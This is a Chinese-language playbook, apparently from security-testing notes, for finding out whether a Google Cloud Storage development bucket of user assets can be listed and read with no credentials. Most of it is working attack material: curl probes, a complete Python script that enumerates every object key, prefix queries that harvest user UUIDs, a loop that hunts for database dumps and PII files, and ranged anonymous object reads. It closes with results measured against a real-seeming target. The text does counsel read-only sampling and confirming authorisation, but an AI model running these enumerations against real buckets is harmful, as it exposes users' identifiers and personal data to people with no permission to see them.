# GCS 开发/预发用户资产桶：匿名列举 + UUID 目录枚举 + 对象匿名读
#
# 场景：从 App/前端 bundle/配置里拿到 dev/pre 环境的桶名（形如 <app>-development-user-assets），
#       想确认两件事：(1) 是否零凭据可列举/可读；(2) 里面有没有 email/phone 类 PII 或库导出。
# 前置：出网可达 storage.googleapis.com；无需任何凭据/Cookie/Token。
# 纪律：只读；不 PUT/DELETE/改 ACL；只抽样 10~20 个对象，不批量下载。

## 步骤 1  最小判据（一发确认可列举）

# Windows（本机常有 fake-IP/全局代理，必须绕过）
curl.exe -sS --noproxy "*" "https://storage.googleapis.com/<BUCKET>/?max-keys=1"

# 判据：HTTP 200 + Content-Type: application/xml + 正文含
#   <ListBucketResult ...><Name>&lt;BUCKET&gt;</Name> ... <IsTruncated>true</IsTruncated> ... <Contents><Key>...
# 注意 v1 风格：不带 list-type=2 时 max-keys / marker 同样生效，翻页用的是 <NextMarker>（不是 v2 的 <NextContinuationToken>）。
# 裸桶根 https://storage.googleapis.com/<BUCKET> 返回 403 AccessDenied 不代表不可列举。

# JSON API 等价判据
curl.exe -sS --noproxy "*" "https://storage.googleapis.com/storage/v1/b/<BUCKET>/o?maxResults=1"
# 期望 200 {"kind":"storage#objects","nextPageToken":"...","items":[{"name":"...","size":"..."}]}

## 步骤 2  全量枚举（v1 marker 翻页 + 前缀/扩展名统计）

#!/usr/bin/env python3
# 用法: python gcs_anon_bucket_v1_marker_enum.py <BUCKET>
import sys, collections
import xml.etree.ElementTree as ET
import requests

BUCKET = sys.argv[1] if len(sys.argv) > 1 else "<BUCKET>"
BASE = f"https://storage.googleapis.com/{BUCKET}/"
NS = "{http://doc.s3.amazonaws.com/2006-03-01}"

s = requests.Session()
s.trust_env = False          # 绕开系统代理/TUN，避免拿到拦截页造成误判

keys, marker, pages = [], None, 0
while True:
    params = {"max-keys": "1000"}
    if marker:
        params["marker"] = marker
    r = s.get(BASE, params=params, timeout=60)
    if r.status_code != 200:
        print(f"[!] HTTP {r.status_code}: {r.text[:200]}")
        break
    root = ET.fromstring(r.content)
    page = [k.text for k in root.iter(NS + "Key")]
    keys.extend(page)
    pages += 1
    trunc = (root.findtext(NS + "IsTruncated") or "false").lower() == "true"
    marker = root.findtext(NS + "NextMarker") or (page[-1] if page else None)
    print(f"[*] page {pages}: keys={len(page)} total={len(keys)} truncated={trunc}")
    if not trunc or not marker:
        break

keys = sorted(set(keys))
print(f"[+] TOTAL unique keys = {len(keys)}")

# 顶层目录与扩展名分布
tops = collections.Counter(k.split("/", 1)[0] for k in keys)
exts = collections.Counter(("." + k.rsplit(".", 1)[-1].lower()) if "." in k.rsplit("/", 1)[-1] else "(noext)" for k in keys)
print("[+] top-level dirs:", dict(tops))
print("[+] extensions:", dict(exts))
print("[+] non-image keys:", sum(1 for k in keys if not k.lower().endswith((".jpg", ".jpeg", ".png", ".webp", ".gif", ".heic", ".svg"))))

## 步骤 3  UUID 目录枚举（列举本身就是枚举能力）

# ?prefix=<dir>/&delimiter=/  → 每个 <CommonPrefixes><Prefix> 对应一个 UUID 目录
curl.exe -sS --noproxy "*" "https://storage.googleapis.com/<BUCKET>/?prefix=users/&delimiter=/&max-keys=1000"
curl.exe -sS --noproxy "*" "https://storage.googleapis.com/<BUCKET>/?prefix=experiences/&delimiter=/&max-keys=1000"
# 判据：<IsTruncated>true 时带 &marker=<NextMarker> 继续，直到收全
# 计数意义：= 可枚举的用户/业务实体 UUID 数（标识符暴露），不是 PII 本身

## 步骤 4  备份/PII 狩猎（决定严重度的关键一步）

for p in Cloud_SQL backup dump export snapshot db sql .sql .sql.gz .csv .bak; do
  echo "== $p"
  curl.exe -sS --noproxy "*" "https://storage.googleapis.com/<BUCKET>/?prefix=$p&max-keys=20" | head -c 400
  echo
done
# 0 个 Key 也要记录（阴性结论），后面才不会重复追

## 步骤 5  对象匿名读（Range 抽样，不整下）

curl.exe -sS --noproxy "*" -r 0-31 "<对象URL>" -D - -o /dev/null
# 判据：206 Partial Content + Content-Type: image/jpeg + Content-Range: bytes 0-31/*

## 步骤 6  阴性对照（必做）

curl.exe -sS --noproxy "*" -o - -w "HTTP %{http_code}\n" "https://storage.googleapis.com/<BUCKET>-zzz/?max-keys=1"
# 期望 404 + <Code>NoSuchBucket</Code>；若也是 200，说明本机代理/劫持改写了响应，全部结论作废。

## 本类目标的实测基线（同族开发桶，供对照）
# 1184 个 Key：users/(646, 156 个 UUID 前缀) + experiences/(538, 269 个 UUID 前缀)，扩展名 100% jpg，非图片 0
# ?prefix=Cloud_SQL → 200 但 0 Key；对象 Range 读 → 206 image/jpeg
# 结论：低危——匿名列举/读取成立，可枚举用户与活动 UUID 前缀及其头像/封面，但无 email/phone 文本
#       不要按「全站用户信息泄露」上报；找库导出请转生产桶 Cloud_SQL 前缀与 Range 分片取证（id 815）

## 失败/误判常见原因
# 1) 只打裸桶根得 403 就判死 → 必须带 ?max-keys= / ?prefix= / ?list-type=2
# 2) 只看第一页 → v1 看 <NextMarker>，v2 看 <NextContinuationToken>；IsTruncated=true 必须翻页
# 3) 本机 TUN/fake-IP/全局代理 → curl --noproxy "*"，requests trust_env=False，并跑步骤 6 阴性对照
# 4) 200 但正文是 HTML/SPA → 桶名被前端托管/CDN 占用，看 Server: UploadServer 与 x-goog-* 头区分
# 5) 对象 404 <Code>NoSuchKey</Code> → 键名错或已删；GCS 不会对不存在的键返回 200
# 6) 桶级 storage/v1/b/<BUCKET> 401、?acl/?cors 403 属正常（只放开了对象 ACL），不改变定性
# 7) 桶名与目标业务无直接关联（第三方/外包/遗留项目）→ 先确认授权与归属再定性